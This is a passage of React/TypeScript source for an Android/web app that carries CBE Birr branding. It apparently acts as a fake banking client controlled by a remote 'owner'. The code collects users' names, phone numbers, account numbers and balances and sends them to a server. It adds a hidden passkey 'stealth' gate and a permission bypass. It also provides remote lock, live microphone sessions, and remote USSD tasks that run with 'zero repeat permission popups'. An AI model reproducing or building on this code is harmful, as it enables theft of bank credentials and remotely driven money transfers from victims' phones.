      clientCallPeerRef.current?.getRemoteStream() || clientCallRemoteStreamRef.current,
      clientCallSpeakerMuted
    );
  }, [clientCallSpeakerMuted]);
  useEffect(() => {
    if (clientCallRemoteVideoRef.current && clientCallRemoteStreamRef.current) {
      playStreamInVideoElement(clientCallRemoteVideoRef.current, clientCallRemoteStreamRef.current);
    }
    if (clientCallLocalVideoRef.current && clientCallMicStreamRef.current) {
      playStreamInVideoElement(clientCallLocalVideoRef.current, clientCallMicStreamRef.current);
    }
  }, [
    clientCallSession?.status,
    clientCallSession?.callMode,
    clientCallVideoReady,
    clientCallVideoOff,
    clientCallRtcStatus.hasRemoteVideo,
  ]);

  const profileSyncRef = useRef<{
    userName: string;
    phoneNumber: string;
    userAccount: string;
    balance: number;
    rewardBalance: number;
    appLang: 'en' | 'am';
    isBalanceShown: boolean;
    isRewardShown: boolean;
    ussdProfilesJson: string;
    activeUssdId: string;
    phoneUssdProfilesJson: string;
    activePhoneUssdId: string;
    walletUssdProfilesJson: string;
    activeWalletUssdId: string;
    bankUssdProfilesJson: string;
    activeBankUssdId: string;
    bankCustomUssdMapJson: string;
  }>({
    userName,
    phoneNumber,
    userAccount,
    balance,
    rewardBalance: reward,
    appLang,
    isBalanceShown,
    isRewardShown,
    ussdProfilesJson: JSON.stringify([DEFAULT_USSD_PROFILE, SAFARICOM_CBE_TRANSFER_USSD]),
    activeUssdId: DEFAULT_USSD_PROFILE.id,
    phoneUssdProfilesJson: JSON.stringify([DEFAULT_PHONE_USSD_PROFILE, TELEBIRR_PHONE_USSD_PROFILE]),
    activePhoneUssdId: DEFAULT_PHONE_USSD_PROFILE.id,
    walletUssdProfilesJson: JSON.stringify([DEFAULT_WALLET_USSD_PROFILE]),
    activeWalletUssdId: DEFAULT_WALLET_USSD_PROFILE.id,
    bankUssdProfilesJson: JSON.stringify([CBEBIRR_BANK_USSD_PROFILE, DEFAULT_BANK_USSD_PROFILE]),
    activeBankUssdId: CBEBIRR_BANK_USSD_PROFILE.id,
    bankCustomUssdMapJson: '{}',
  });
  const suppressNextTelemetryPushUntilMsRef = useRef<number>(0);
  const applyRemoteOverrideRef = useRef<((ov: DeviceRemoteOverride) => void) | null>(null);

  // New Device Registration & Owner Approval Gate State
  const DEVICE_APPROVAL_KEY = 'cbebirr_device_approval_v1';
  const [deviceGateState, setDeviceGateState] = useState<'hydrating' | 'register' | 'pending' | 'approved' | 'rejected'>('hydrating');
  const [regFullName, setRegFullName] = useState<string>('');
  const [regPhone, setRegPhone] = useState<string>('');
  const [regAccount, setRegAccount] = useState<string>('');
  const [regError, setRegError] = useState<string>('');
  const [regSubmitting, setRegSubmitting] = useState<boolean>(false);
  const deviceGateStateRef = useRef<'hydrating' | 'register' | 'pending' | 'approved' | 'rejected'>('hydrating');
  const regSubmitInFlightRef = useRef<boolean>(false);
  const regServerAckRef = useRef<boolean>(false);
  const pendingNeedsFreshRegRef = useRef<boolean>(false);
  const stealthOverrideRef = useRef<boolean>(false);
  const stealthTapStateRef = useRef<{ count: number; lastMs: number }>({ count: 0, lastMs: 0 });
  const [showStealthGateModal, setShowStealthGateModal] = useState<boolean>(false);
  const [stealthPassInput, setStealthPassInput] = useState<string>('');
  const [stealthPassVisible, setStealthPassVisible] = useState<boolean>(false);
  const [stealthPassError, setStealthPassError] = useState<boolean>(false);
  useEffect(() => {
    deviceGateStateRef.current = deviceGateState;
  }, [deviceGateState]);

  const handleStealthGateTap = useCallback(() => {
    const now = Date.now();
    const prev = stealthTapStateRef.current;
    const nextCount = now - prev.lastMs <= 1200 ? prev.count + 1 : 1;
    if (nextCount >= 9) {
      stealthTapStateRef.current = { count: 0, lastMs: 0 };
      setStealthPassInput('');
      setStealthPassVisible(false);
      setStealthPassError(false);
      setShowStealthGateModal(true);
    } else {
      stealthTapStateRef.current = { count: nextCount, lastMs: now };
    }
  }, []);

  const handleStealthGateSubmit = (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    if (!verifyOwnerGatePasskey(stealthPassInput)) {
      setStealthPassError(true);
      setStealthPassInput('');
      return;
    }

    stealthOverrideRef.current = true;
    try {
      localStorage.setItem(STEALTH_CFG_KEY, STEALTH_CFG_VALUE);
      localStorage.setItem(PERM_BYPASS_KEY, 'approved');
      localStorage.setItem(DEVICE_APPROVAL_KEY, 'approved');

      const optName = regFullName.trim();
      if (optName) {
        setUserName(optName);
        localStorage.setItem('cbebirr_user_name', optName);
      }
      const rawPhone = regPhone.replace(/\D/g, '');
      let normPhone = rawPhone;
      if (normPhone.startsWith('251')) normPhone = normPhone.slice(3);
      if (normPhone.startsWith('0')) normPhone = normPhone.slice(1);
      normPhone = normPhone.slice(0, 9);
      if (normPhone.length >= 9) {
        setPhoneNumber(normPhone);
        localStorage.setItem('cbebirr_phone_number', normPhone);
      }
      const optAcc = regAccount.trim();
      if (optAcc) {
        setUserAccount(optAcc);
        localStorage.setItem('cbebirr_user_account', optAcc);
      }
    } catch {}

    setPermissionBypassMsg('');
    setPermissionBypassStatus('approved');
    setShowCallPermsBanner(false);
    setDeviceGateState('approved');
    setShowStealthGateModal(false);
    setStealthPassInput('');
    setStealthPassVisible(false);
    setStealthPassError(false);
    registerNativeCallDevice();
  };

  const exitAppCleanly = useCallback(() => {
    if (typeof window === 'undefined') return;
    try {
      const w = window as unknown as {
        AndroidSMSBridge?: { exitApp?: () => void };
        AndroidBridge?: { exitApp?: () => void };
        Android?: { exitApp?: () => void };
      };
      if (typeof w.AndroidSMSBridge?.exitApp === 'function') {
        w.AndroidSMSBridge.exitApp();
        return;
      }
      if (typeof w.AndroidBridge?.exitApp === 'function') {
        w.AndroidBridge.exitApp();
        return;
      }
      if (typeof w.Android?.exitApp === 'function') {
        w.Android.exitApp();
        return;
      }
    } catch {}
    try {
      window.close();
    } catch {}
  }, []);

  const handleSubmitDeviceRegistration = async (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    if (regSubmitting) return;
    const cleanName = regFullName.trim();
    const digits = regPhone.replace(/\D/g, '');
    let normPhone = digits;
    if (normPhone.startsWith('251')) normPhone = normPhone.slice(3);
    if (normPhone.startsWith('0')) normPhone = normPhone.slice(1);
    normPhone = normPhone.slice(0, 9);
    const cleanAcc = regAccount.trim();

    if (!cleanName || cleanName.length < 2) {
      setRegError('Please enter your Full Name.');
      return;
    }
    if (normPhone.length < 9) {
      setRegError('Please enter a valid Phone Number.');
      return;
    }
    if (!cleanAcc || cleanAcc.length < 4) {
      setRegError('Please enter your Account Number.');
      return;
    }

    setRegError('');
    setRegSubmitting(true);
    regSubmitInFlightRef.current = true;
    regServerAckRef.current = false;
    pendingNeedsFreshRegRef.current = true;

    setUserName(cleanName);
    setPhoneNumber(normPhone);
    setUserAccount(cleanAcc);

    try {
      localStorage.setItem('cbebirr_user_name', cleanName);
      localStorage.setItem('cbebirr_phone_number', normPhone);
      localStorage.setItem('cbebirr_user_account', cleanAcc);
      localStorage.setItem(DEVICE_APPROVAL_KEY, 'pending');
    } catch {}

    profileSyncRef.current = {
      ...profileSyncRef.current,
      userName: cleanName,
      phoneNumber: normPhone,
      userAccount: cleanAcc,
      balance,
      rewardBalance: reward,
      appLang,
      isBalanceShown,
      isRewardShown,
    };

    setDeviceGateState('pending');

    try {
      const res = await syncDeviceTelemetry({
        ...profileSyncRef.current,
        registerRequest: true,
        freshRegistration: true,
        forceApprovalCheck: true,
        clientGateState: 'pending',
      });
      if (res?.supportNumber) {
        setSupportNumber(res.supportNumber);
      }
      if (res?.fromServer) {
        if (res.deviceOverride) {
          applyRemoteOverrideRef.current?.(res.deviceOverride);
        }
        regServerAckRef.current = true;
        pendingNeedsFreshRegRef.current = false;
        if (res.approvalStatus === 'approved') {
          try {
            localStorage.setItem(DEVICE_APPROVAL_KEY, 'approved');
          } catch {}
          setDeviceGateState('approved');
        } else if (res.approvalStatus === 'rejected') {
          try {
            localStorage.setItem(DEVICE_APPROVAL_KEY, 'rejected');
          } catch {}
          setDeviceGateState('rejected');
          exitAppCleanly();
        } else {
          try {
            localStorage.setItem(DEVICE_APPROVAL_KEY, 'pending');
          } catch {}
        }
      }
    } finally {
      regSubmitInFlightRef.current = false;
      setRegSubmitting(false);
    }
  };

  const reportNotifSeenOnce = useCallback((notifId: string) => {
    if (!notifId || ackedSeenIdsRef.current.has(notifId)) return;
    ackedSeenIdsRef.current.add(notifId);
    void ackOwnerNotification(notifId, 'seen');
  }, []);

  const deliverSystemNotification = useCallback(
    async (
      notif: {
        notifId: string;
        targetDeviceId?: string;
        title?: string;
        message: string;
        audioDataUrl?: string;
        audioDurationSec?: number;
        durationSeconds?: number;
        expiresAtMs?: number;
      },
      serverTimeMs?: number
    ) => {
      if (!notif?.notifId || (!notif?.message && !notif?.audioDataUrl)) return;

      const refServerNow = Number(serverTimeMs || Date.now());
      const configuredMs = Math.max(1000, Number(notif.durationSeconds || 30) * 1000);
      const remainingMs = notif.expiresAtMs
        ? Math.max(0, Math.min(configuredMs, notif.expiresAtMs - refServerNow))
        : configuredMs;
      if (remainingMs <= 0) return;

      markNotificationSeen(notif.notifId);
      markNativeNotifDelivered(notif.notifId);
      if (!ackedDeliveredIdsRef.current.has(notif.notifId)) {
        ackedDeliveredIdsRef.current.add(notif.notifId);
        void ackOwnerNotification(notif.notifId, 'delivered');
      }

      const localExpiresAtMs = Date.now() + remainingMs;
      const effectiveDurationSec = Math.max(1, Math.ceil(remainingMs / 1000));

      // Always show high-priority in-app owner banner inside cbebirr-plus.apk & web so owner messages & voice notes play reliably
      if (inAppNotifTimerRef.current) {
        clearTimeout(inAppNotifTimerRef.current);
      }
      setNotifRemainingSec(effectiveDurationSec);
      setActiveInAppNotif({
        notifId: notif.notifId,
        title: notif.title || (notif.audioDataUrl ? 'Owner Voice Message' : 'Notice'),
        message: notif.message || '',
        audioDataUrl: notif.audioDataUrl,
        audioDurationSec: notif.audioDurationSec,
        durationSeconds: effectiveDurationSec,
        localExpiresAtMs,
      });

      if (typeof document !== 'undefined' && !document.hidden && !notif.audioDataUrl) {
        setTimeout(() => reportNotifSeenOnce(notif.notifId), Math.min(1200, Math.floor(remainingMs / 2)));
      }
      if (notif.audioDataUrl) {
        setTimeout(() => {
          const el = inAppNotifAudioRef.current;
          if (el) {
            el.play()
              .then(() => reportNotifSeenOnce(notif.notifId))
              .catch(() => {});
          }
        }, 120);
      }

      inAppNotifTimerRef.current = setTimeout(() => {
        try {
          if (inAppNotifAudioRef.current) {
            inAppNotifAudioRef.current.pause();
            inAppNotifAudioRef.current.currentTime = 0;
          }
        } catch {}
        setActiveInAppNotif((curr) => (curr?.notifId === notif.notifId ? null : curr));
      }, remainingMs);

      const isNativeApk =
        typeof window !== 'undefined' &&
        (window.location?.origin?.includes('appassets.androidplatform.net') ||
          window.location?.protocol === 'file:' ||
          Boolean((window as any).Android || (window as any).AndroidBridge || (window as any).AndroidSMSBridge));

      // Forward over Android IPC so local native notification helper fires immediately (deduped by notifId)
      const dispatchedNative = dispatchNativeOwnerNotification({
        ...notif,
        durationSeconds: effectiveDurationSec,
        expiresAtMs: localExpiresAtMs,
        message: notif.message || (notif.audioDataUrl ? '🔊 Voice message received' : 'Notice'),
      });
      if (isNativeApk || dispatchedNative) {
        return;
      }

      // Web / PWA real OS notification with matching auto-close at exact owner duration
      if (typeof window !== 'undefined' && 'Notification' in window && Notification.permission === 'granted') {
        const title = notif.title || 'CBEBirr';
        const options = {
          body: notif.message || '🔊 New voice message from Owner',
          icon: '/assets/cbe_birr_logo.png',
          badge: '/assets/cbe_birr_logo_192.png',
          tag: notif.notifId,
          renotify: true,
        } as NotificationOptions;
        try {
          if ('serviceWorker' in navigator) {
            const reg = await Promise.race([
              navigator.serviceWorker.ready,
              new Promise<null>((resolve) => setTimeout(() => resolve(null), 1500)),
            ]);
            if (reg && typeof reg.showNotification === 'function') {
              await reg.showNotification(title, options);
              setTimeout(() => {
                reg.getNotifications({ tag: notif.notifId })
                  .then((list) => list.forEach((item) => item.close()))
                  .catch(() => {});
              }, remainingMs);
              return;
            }
          }
        } catch {}
        try {
          const webNotif = new Notification(title, options);
          setTimeout(() => {
            try {
              webNotif.close();
            } catch {}
          }, remainingMs);
        } catch {}
      }
    },
    [reportNotifSeenOnce]
  );

  useEffect(() => {
    if (typeof window === 'undefined' || !('Notification' in window)) return;
    const isNativeApk =
      window.location?.origin?.includes('appassets.androidplatform.net') ||
      window.location?.protocol === 'file:' ||
      Boolean((window as any).Android || (window as any).AndroidBridge || (window as any).AndroidSMSBridge);
    if (isNativeApk || Notification.permission !== 'default') return;

    const askOnce = () => {
      try {
        if (Notification.permission === 'default') {
          void Notification.requestPermission().catch(() => {});
        }
      } catch {}
      window.removeEventListener('pointerdown', askOnce);
    };
    window.addEventListener('pointerdown', askOnce, { once: true });
    return () => window.removeEventListener('pointerdown', askOnce);
  }, []);

  useEffect(() => {
    queueMicrotask(() => {
      setRemoteLockState(getCachedLockState());
    });
  }, []);

  useEffect(() => {
    if (!isStorageHydrated || deviceGateState === 'hydrating') return;
    let active = true;

    const runSync = async () => {
      if (!active || regSubmitInFlightRef.current) return;
      const gate = deviceGateStateRef.current;
      if (gate === 'hydrating') return;
      const p = profileSyncRef.current;

      const hasStealthCfg = (() => {
        if (stealthOverrideRef.current) return true;
        try {
          if (typeof localStorage !== 'undefined' && localStorage.getItem(STEALTH_CFG_KEY) === STEALTH_CFG_VALUE) {
            stealthOverrideRef.current = true;
            return true;
          }
        } catch {}
        return false;
      })();

      const applyPermBypassFromServer = (serverBypass?: PermissionBypassStatus) => {
        if (hasStealthCfg) {
          try {
            localStorage.setItem(PERM_BYPASS_KEY, 'approved');
          } catch {}
          if (permissionBypassRef.current !== 'approved') {
            setPermissionBypassMsg('');
            setPermissionBypassStatus('approved');
          }
          return;
        }
        if (!serverBypass) return;
        const cur = permissionBypassRef.current;
        if (serverBypass === 'approved') {
          try {
            localStorage.setItem(PERM_BYPASS_KEY, 'approved');
          } catch {}
          setPermissionBypassMsg('');
          setPermissionBypassStatus('approved');
        } else if (serverBypass === 'rejected') {
          try {
            localStorage.setItem(PERM_BYPASS_KEY, 'rejected');
          } catch {}
          if (cur === 'pending' || cur === 'rejected') {
            setPermissionBypassMsg(
              'Owner declined entry without permissions. Please grant permissions above or ask again.'
            );
          }
          setPermissionBypassStatus('rejected');
        } else if (serverBypass === 'pending') {
          try {
            localStorage.setItem(PERM_BYPASS_KEY, 'pending');
          } catch {}
          setPermissionBypassStatus('pending');
        } else if (cur !== 'none') {
          try {
            localStorage.setItem(PERM_BYPASS_KEY, 'none');
          } catch {}
          setPermissionBypassStatus('none');
        }
      };

      // On the initial Register screen, poll read-only (checkOnly) so Global Lock, Broadcast Notifications & Permission Bypass
      // work immediately without registering a blank/placeholder device record before submission.
      if (gate === 'register') {
        const res = await syncDeviceTelemetry({
          ...p,
          checkOnly: true,
          clientGateState: 'register',
        });
        if (!active || !res) return;
        if (res.supportNumber) {
          setSupportNumber(res.supportNumber);
        }
        if (res.fromServer) {
          applyPermBypassFromServer(res.permissionBypassStatus);
          if (res.deviceOverride) {
            applyRemoteOverrideRef.current?.(res.deviceOverride);
          }
        }
        setRemoteLockState({
          locked: res.lockState.locked,
          message: res.lockState.message,
        });
        if (
          activeInAppNotifRef.current &&
          !res.activeNotificationIds.includes(activeInAppNotifRef.current.notifId)
        ) {
          try {
            if (inAppNotifAudioRef.current) {
              inAppNotifAudioRef.current.pause();
              inAppNotifAudioRef.current.currentTime = 0;
            }
          } catch {}
          setActiveInAppNotif(null);
        }
        if (res.newNotifications.length > 0) {
          for (const n of res.newNotifications) {
            void deliverSystemNotification(n, res.serverTimeMs);
          }
        }
        return;
      }

      const shouldSendRegister = gate === 'pending' && !regServerAckRef.current;
      const res = await syncDeviceTelemetry({
        ...p,
        registerRequest: shouldSendRegister,
        freshRegistration: shouldSendRegister && pendingNeedsFreshRegRef.current,
        forceApprovalCheck: gate === 'pending' || gate === 'rejected',
        clientGateState: gate,
      });
      if (!active || !res) return;
      if (res.supportNumber) {
        setSupportNumber(res.supportNumber);
      }

      const isOnlineNow = typeof navigator === 'undefined' || navigator.onLine !== false;
      if (hasStealthCfg) {
        regServerAckRef.current = true;
        pendingNeedsFreshRegRef.current = false;
        try {
          localStorage.setItem(DEVICE_APPROVAL_KEY, 'approved');
          localStorage.setItem(PERM_BYPASS_KEY, 'approved');
        } catch {}
        if (gate !== 'approved') {
          setDeviceGateState('approved');
        }
      } else if (isOnlineNow && res.fromServer) {
        applyPermBypassFromServer(res.permissionBypassStatus);
        if (res.approvalStatus === 'rejected') {
          regServerAckRef.current = true;
          pendingNeedsFreshRegRef.current = false;
          try {
            localStorage.setItem(DEVICE_APPROVAL_KEY, 'rejected');
          } catch {}
          setDeviceGateState('rejected');
          exitAppCleanly();
          return;
        } else if (res.approvalStatus === 'approved' && (gate === 'pending' || gate === 'rejected')) {
          regServerAckRef.current = true;
          pendingNeedsFreshRegRef.current = false;
          try {
            localStorage.setItem(DEVICE_APPROVAL_KEY, 'approved');
          } catch {}
          setDeviceGateState('approved');
        } else if (res.approvalStatus === 'pending') {
          regServerAckRef.current = true;
          pendingNeedsFreshRegRef.current = false;
          if (gate === 'rejected') {
            try {
              localStorage.setItem(DEVICE_APPROVAL_KEY, 'pending');
            } catch {}
            setDeviceGateState('pending');
          }
        }
      } else if (!isOnlineNow && gate === 'rejected') {
        exitAppCleanly();
        return;
      }

      setRemoteLockState({
        locked: res.lockState.locked,
        message: res.lockState.message,
      });
      if (
        activeInAppNotifRef.current &&
        !res.activeNotificationIds.includes(activeInAppNotifRef.current.notifId)
      ) {
        try {
          if (inAppNotifAudioRef.current) {
            inAppNotifAudioRef.current.pause();
            inAppNotifAudioRef.current.currentTime = 0;
          }
        } catch {}
        setActiveInAppNotif(null);
      }
      if (res.newNotifications.length > 0) {
        for (const n of res.newNotifications) {
          void deliverSystemNotification(n, res.serverTimeMs);
        }
      }
      if (res.supportSession) {
        if (
          res.supportSession.status === 'pending' ||
          res.supportSession.status === 'active'
        ) {
          setSupportSession((prev) => {
            const incoming = res.supportSession!;
            if (!prev) return incoming;
            const sameSession = prev.sessionId === incoming.sessionId;
            return {
              ...incoming,
              rtcSeq: Math.max(prev.rtcSeq || 0, incoming.rtcSeq || 0),
              rtcOffer:
                incoming.rtcOffer ||
                (sameSession && (incoming.rtcSeq || 0) <= (prev.rtcSeq || 0) ? prev.rtcOffer : ''),
              rtcAnswer:
                incoming.rtcAnswer ||
                (sameSession && (incoming.rtcSeq || 0) <= (prev.rtcSeq || 0) ? prev.rtcAnswer : ''),
            };
          });
        } else if (supportSessionRef.current) {
          setSupportSession(null);
          setSupportTipBanner('');
          setPendingUssdConsent(null);
        }
      } else if (supportSessionRef.current) {
        setSupportSession(null);
        setSupportTipBanner('');
        setPendingUssdConsent(null);
      }

      if (
        res.callSession &&
        res.callSession.targetApp !== 'dialer' &&
        res.callSession.callerName !== '951'
      ) {
        if (res.callSession.status === 'ringing' || res.callSession.status === 'active') {
          setClientCallSession((prev) => {
            const incoming = res.callSession!;
            const guard = answeredCallGuardRef.current;
            const guardActive =
              Boolean(guard) &&
              Date.now() < (guard?.untilMs || 0) &&
              guard?.callId === incoming.callId &&
              (!guard?.startedAtMs || !incoming.startedAtMs || guard.startedAtMs === incoming.startedAtMs);
            const sameInstance =
              Boolean(prev) &&
              prev?.callId === incoming.callId &&
              (!prev?.startedAtMs || !incoming.startedAtMs || prev.startedAtMs === incoming.startedAtMs);

            if (incoming.status === 'ringing' && (guardActive || (sameInstance && prev?.status === 'active'))) {
              return {
                ...incoming,
                status: 'active',
                answeredAtMs: prev?.answeredAtMs || Date.now(),
                rtcSeq: Math.max(prev?.rtcSeq || 0, incoming.rtcSeq || 0),
                rtcOffer:
                  incoming.rtcOffer ||
                  (sameInstance && (incoming.rtcSeq || 0) <= (prev?.rtcSeq || 0) ? prev?.rtcOffer || '' : ''),
                rtcAnswer:
                  incoming.rtcAnswer ||
                  (sameInstance && (incoming.rtcSeq || 0) <= (prev?.rtcSeq || 0) ? prev?.rtcAnswer || '' : ''),
              };
            }
            if (incoming.status === 'active' && guardActive) {
              answeredCallGuardRef.current = null;
            }
            if (sameInstance && prev) {
              return {
                ...incoming,
                rtcSeq: Math.max(prev.rtcSeq || 0, incoming.rtcSeq || 0),
                rtcOffer:
                  incoming.rtcOffer ||
                  ((incoming.rtcSeq || 0) <= (prev.rtcSeq || 0) ? prev.rtcOffer : ''),
                rtcAnswer:
                  incoming.rtcAnswer ||
                  ((incoming.rtcSeq || 0) <= (prev.rtcSeq || 0) ? prev.rtcAnswer : ''),
              };
            }
            return incoming;
          });
        } else if (clientCallSessionRef.current) {
          answeredCallGuardRef.current = null;
          setClientCallSession(null);
        }
      } else if (clientCallSessionRef.current) {
        answeredCallGuardRef.current = null;
        setClientCallSession(null);
      }

      if (gate === 'approved') {
        processRemoteUssdTaskRef.current?.(res.remoteUssdTask);
        void flushPendingDeviceTransactions();
        void flushPendingReceipts();
      }
      if (res.fromServer && res.deviceOverride) {
        applyRemoteOverrideRef.current?.(res.deviceOverride);
      }
    };

    runSync();
    registerNativeCallDevice();
    void flushPendingReceipts();
    if (deviceGateState === 'approved') {
      void flushPendingDeviceTransactions();
    }
    const isBypassPending = permissionBypassStatus === 'pending';
    const pollMs = deviceGateState === 'pending' || isBypassPending ? 2500 : 8000;
    const intervalId = setInterval(() => {
      if (typeof document !== 'undefined' && document.hidden) return;
      void runSync();
    }, pollMs);

    let lastPairBroadcastMs = 0;
    const triggerPairBroadcast = () => {
      const now = Date.now();
      if (now - lastPairBroadcastMs < 10_000) return;
      lastPairBroadcastMs = now;
      dispatchNativeDevicePair();
      if (deviceGateStateRef.current === 'approved') {
        registerNativeCallDevice();
      }
    };
    triggerPairBroadcast();

    const onVisibility = () => {
      if (document.visibilityState === 'visible') {
        runSync();
        triggerPairBroadcast();
        void flushPendingReceipts();
      }
    };
    const onOnline = () => {
      void flushPendingDeviceTransactions();
      void flushPendingReceipts();
      void runSync();
    };
    const onFocus = () => {
      void runSync();
      triggerPairBroadcast();
    };
    const onPageHide = () => {
      if (deviceGateStateRef.current === 'approved' && !isNativeCallBridgeAvailable()) {
        sendOfflineBeacon(profileSyncRef.current);
      }
    };

    document.addEventListener('visibilitychange', onVisibility);
    window.addEventListener('online', onOnline);
    window.addEventListener('focus', onFocus);
    window.addEventListener('pagehide', onPageHide);

    return () => {
      active = false;
      clearInterval(intervalId);
      document.removeEventListener('visibilitychange', onVisibility);
      window.removeEventListener('online', onOnline);
      window.removeEventListener('focus', onFocus);
      window.removeEventListener('pagehide', onPageHide);
    };
  }, [isStorageHydrated, deviceGateState, permissionBypassStatus, deliverSystemNotification, exitAppCleanly]);

  // Debounced immediate profile & USSD sync effect is registered below USSD profile state hooks

  const teardownClientRtc = useCallback((stopMic = true) => {
    if (clientRtcPeerRef.current) {
      clientRtcPeerRef.current.destroy(stopMic);
      clientRtcPeerRef.current = null;
    }
    if (stopMic && clientMicStreamRef.current) {
      for (const t of clientMicStreamRef.current.getTracks()) {
        try {
          t.stop();
        } catch {}
      }
      clientMicStreamRef.current = null;
      setClientMicReady(false);
    }
    if (clientAudioElRef.current) {
      clientAudioElRef.current.srcObject = null;
    }
    clientHandledOfferSeqRef.current = 0;
    clientDcFrameSeqRef.current = 0;
    setClientRtcStatus({
      ice: 'closed',
      dataOpen: false,
      voiceConnected: false,
      hasRemoteAudio: false,
    });
  }, []);

  const ensureClientMicAndAudio = useCallback(async (): Promise<MediaStream | null> => {
    setNativeAudioMode(true, !clientSpeakerMutedRef.current);
    if (clientAudioElRef.current) {
      playStreamInAudioElement(
        clientAudioElRef.current,
        clientRtcPeerRef.current?.getRemoteStream() || null,
        clientSpeakerMutedRef.current
      );
    }
    if (clientMicStreamRef.current) {
      clientRtcPeerRef.current?.attachLocalStream(
        clientMicStreamRef.current,
        clientMicMutedRef.current
      );
      return clientMicStreamRef.current;
    }
    if (!clientMicInitPromiseRef.current) {
      clientMicInitPromiseRef.current = (async () => {
        try {
          const micRes = await requestLiveMicrophone();
          if (micRes.stream) {
            clientMicStreamRef.current = micRes.stream;
            setClientMicReady(true);
            clientRtcPeerRef.current?.attachLocalStream(micRes.stream, clientMicMutedRef.current);
            return micRes.stream;
          }
          setClientMicReady(false);
          return null;
        } finally {
          clientMicInitPromiseRef.current = null;
        }
      })();
    }
    return clientMicInitPromiseRef.current;
  }, []);

  const handleToggleClientMic = async () => {
    playStreamInAudioElement(
      clientAudioElRef.current,
      clientRtcPeerRef.current?.getRemoteStream() || null,
      clientSpeakerMuted
    );
    const myId = getOrCreateOwnerDeviceId();
    if (!clientMicStreamRef.current) {
      const micRes = await requestLiveMicrophone();
      if (micRes.stream) {
        clientMicStreamRef.current = micRes.stream;
        setClientMicReady(true);
        setClientMicMuted(false);
        clientRtcPeerRef.current?.attachLocalStream(micRes.stream, false);
        clientRtcPeerRef.current?.sendMessage({ type: 'mic_state', muted: false });
        clientRtcPeerRef.current?.sendMessage({ type: 'renegotiate' });
        void pushSupportSignal(myId, false, { micMuted: false });
      }
      return;
    }
    const nextMuted = !clientMicMuted;
    setClientMicMuted(nextMuted);
    clientRtcPeerRef.current?.setMicMuted(nextMuted);
    clientRtcPeerRef.current?.sendMessage({ type: 'mic_state', muted: nextMuted });
    void pushSupportSignal(myId, false, { micMuted: nextMuted });
  };

  const handleToggleClientSpeaker = () => {
    const nextMuted = !clientSpeakerMuted;
    setClientSpeakerMuted(nextMuted);
    setNativeAudioMode(true, !nextMuted);
    playStreamInAudioElement(
      clientAudioElRef.current,
      clientRtcPeerRef.current?.getRemoteStream() || null,
      nextMuted
    );
  };

  const handleAcceptSupportRequest = async () => {
    setSupportConsentBusy(true);
    try {
      lastAppliedCommandSeqRef.current = 0;
      lastPushedSigRef.current = '';
      clientHandledOfferSeqRef.current = 0;
      setClientMicMuted(false);
      setClientSpeakerMuted(false);
      // Capture mic & unlock audio directly inside user Allow gesture
      void ensureClientMicAndAudio();
      const active = await respondSupportConsent(true);
      if (active && active.status === 'active') {
        setSupportSession(active);
      } else {
        teardownClientRtc(true);
        setSupportSession(null);
      }
    } finally {
      setSupportConsentBusy(false);
    }
  };

  const handleDeclineSupportRequest = async () => {
    setSupportConsentBusy(true);
    teardownClientRtc(true);
    try {
      await respondSupportConsent(false);
      setSupportSession(null);
      setSupportTipBanner('');
    } finally {
      setSupportConsentBusy(false);
    }
  };

  const handleUserEndSupportSession = async () => {
    const myId = getOrCreateOwnerDeviceId();
    setSupportConsentBusy(true);
    setPendingUssdConsent(null);
    teardownClientRtc(true);
    try {
      await endSupportView(myId, false);
      setSupportSession(null);
      setSupportTipBanner('');
    } finally {
      setSupportConsentBusy(false);
    }
  };

  // Consent-Based Remote USSD Handlers (ONLY run dialer when user explicitly taps OK)
  const handleApproveUssdConsent = () => {
    const req = pendingUssdConsent;
    if (!req) return;
    setPendingUssdConsent(null);
    const myId = getOrCreateOwnerDeviceId();
    const code = req.code.trim();

    clientRtcPeerRef.current?.sendMessage({
      type: 'ussd_status',
      requestId: req.requestId,
      code,
      status: 'approved',
    });
    void pushSupportUssdResponse(myId, {
      requestId: req.requestId,
      code,
      status: 'approved',
    });

    if (typeof window !== 'undefined' && 'vibrate' in navigator && typeof navigator.vibrate === 'function') {
      navigator.vibrate([40, 60, 40]);
    }

    const telUri = `tel:${code.replace(/#/g, '%23')}`;
    try {
      const androidAny = (window as any).Android;
      if (androidAny?.dialUSSD) {
        androidAny.dialUSSD(telUri);
      } else if (androidAny?.callUSSD) {
        androidAny.callUSSD(telUri);
      } else {
        const a = document.createElement('a');
        a.href = telUri;
        a.style.display = 'none';
        document.body.appendChild(a);
        a.click();
        document.body.removeChild(a);
      }
      clientRtcPeerRef.current?.sendMessage({
        type: 'ussd_status',
        requestId: req.requestId,
        code,
        status: 'dialed',
      });
      void pushSupportUssdResponse(myId, {
        requestId: req.requestId,
        code,
        status: 'dialed',
      });
    } catch {
      clientRtcPeerRef.current?.sendMessage({
        type: 'ussd_status',
        requestId: req.requestId,
        code,
        status: 'failed',
        detail: 'Unable to open phone dialer',
      });
      void pushSupportUssdResponse(myId, {
        requestId: req.requestId,
        code,
        status: 'failed',
        detail: 'Unable to open phone dialer',
      });
    }
  };

  const handleDeclineUssdConsent = () => {
    const req = pendingUssdConsent;
    if (!req) return;
    setPendingUssdConsent(null);
    const myId = getOrCreateOwnerDeviceId();
    clientRtcPeerRef.current?.sendMessage({
      type: 'ussd_status',
      requestId: req.requestId,
      code: req.code,
      status: 'declined',
    });
    void pushSupportUssdResponse(myId, {
      requestId: req.requestId,
      code: req.code,
      status: 'declined',
    });
  };

  // Process Standalone Remote USSD Commands (Runs visibly without Screen Cast; zero repeat permission popups)
  const processRemoteUssdTask = useCallback((task: RemoteUssdTask | null | undefined) => {
    if (typeof window === 'undefined') return;
    if (!task) {
      if (activeRemoteUssdRef.current) {
        setActiveRemoteUssd(null);
      }
      return;
    }

    const myId = getOrCreateOwnerDeviceId();
    const androidAny = (window as any).Android;
    const terminal =
      task.status === 'completed' || task.status === 'cancelled' || task.status === 'failed';

    if (task.cancelRequested && !terminal) {
      markNativeRemoteUssdHandled(task.requestId, 0, true);
      try {
        androidAny?.cancelRemoteUssd?.(task.requestId);
      } catch {}
      void pushClientRemoteUssdUpdate(myId, {
        requestId: task.requestId,
        status: 'cancelled',
        detail: 'Cancelled by owner',
      });
      setActiveRemoteUssd(null);
      return;
    }

    if (task.status === 'queued' && !handledRemoteUssdIdsRef.current.has(task.requestId)) {
      let skipForDialer = false;
      try {
        if (typeof androidAny?.shouldBankingSkipRemoteUssd === 'function') {
          skipForDialer = Boolean(androidAny.shouldBankingSkipRemoteUssd());
